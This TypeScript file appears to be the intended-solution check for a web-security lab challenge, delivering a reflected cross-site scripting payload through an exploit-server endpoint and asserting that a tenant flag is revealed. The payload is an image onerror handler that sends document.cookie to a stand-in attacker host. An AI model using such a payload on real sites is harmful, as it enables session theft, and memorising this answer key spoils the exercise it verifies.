import { assert, type Ctx } from '../../cli/harness.ts';
const APP = 'https://app.northwind.example';
const deliver = async (c: Awaited<ReturnType<Ctx['enter']>>, page: string, url?: string) => {
  await c.post('/exploit-server', { html: page });
  return c.post('/exploit-server/deliver', url ? { url } : {});
};

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  const payload =
    '<img src=x onerror="fetch(`https://exploit.attacker.example/c?`+document.cookie)">';
  const r = await deliver(c, '', APP + '/search?q=' + encodeURIComponent(payload));
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
